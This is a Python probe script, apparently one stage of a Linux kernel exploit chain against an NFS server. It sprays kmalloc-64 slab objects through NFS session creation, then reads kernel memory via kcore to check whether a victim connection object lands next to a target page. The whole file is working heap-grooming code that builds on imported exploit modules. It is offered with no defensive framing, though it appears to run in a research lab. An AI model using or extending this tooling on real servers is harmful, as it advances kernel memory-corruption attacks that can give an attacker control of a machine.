#!/usr/bin/env python3
"""sat_probe2: guard -> saturate kmalloc-64 to free==0 -> bare CREATE victim.
Checks whether the victim's own conn allocation then puts a fresh kmalloc-64
page at slot_page+1.  Root + TF_KC=1 (slabinfo and kcore).
Env: S2_N iterations, S2_FILL.
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
N = int(os.environ.get("S2_N", "6"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402
import e1_tmpbuf as E      # noqa: E402
import tf2_chain as TC     # noqa: E402

K = T.KCX
CACHED, SLOTS = 100, 42
TAG = 0x53320000


def free64():
    return (TC.slabinfo().get("kmalloc-64") or {}).get("free")


def free96():
    return (TC.slabinfo().get("kmalloc-96") or {}).get("free")


def pinfo(pg):
    p = K.page(pg) or {}
    try:
        mem = K.read(pg, 0x1000)
    except Exception:                                    # noqa: BLE001
        mem = b""
    nconn = sum(1 for o in range(0, len(mem) - 0x40 + 1, 0x40)
                if C2.is_conn(mem, o) is not None)
    return p, nconn, sum(1 for b in mem if b)


def saturate(ch, tagbase):
    total = 0
    for _ in range(40):
        f = free64()
        if f == 0:
            break
        _s, made = E.spray_names(ch, min(32, max(1, f or 32)),
                                 tag=tagbase + total, sock=ch.cn)
        total += made
        if made == 0:
            break
    return total


def main():
    ch = T._new_chain()
    ch.fill96(n=int(os.environ.get("S2_FILL", "96")), why="s2")
    print("[s2] fill: free96=%s free64=%s" % (free96(), free64()), flush=True)
    guard, _c, _r = ch.cn.create_session(CACHED, SLOTS, "guard")
    print("[s2] guard free96=%s free64=%s" % (free96(), free64()), flush=True)
    hits = 0
    for k in range(N):
        made = saturate(ch, TAG + (k << 10))
        f = free64()
        sid, cached, reqs = ch.cn.create_session(CACHED, SLOTS, "v%d" % k)
        s = K.sess(sid)
        if not s:
            print("[s2] k=%d sat=%d free64=%s session?" % (k, made, f),
                  flush=True)
            continue
        slots = [K.q(s + 176 + 8 * i) for i in range(SLOTS)]
        X = slots[0] & ~0xFFF
        npages = len({a & ~0xFFF for a in slots})
        p1, c1, nz1 = pinfo(X + 0x1000)
        hit = (p1.get("objects") == 64 and c1 > 0)
        hits += hit
        print("[s2] k=%d sat=%d free64=%s free96=%s pages=%d X=%#x "
              "X+1=%r conns=%d nz=%d %s" %
              (k, made, f, free96(), npages, X, p1, c1, nz1,
               "HIT" if hit else ""), flush=True)
    print("[s2] SUMMARY hits=%d/%d" % (hits, N), flush=True)
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
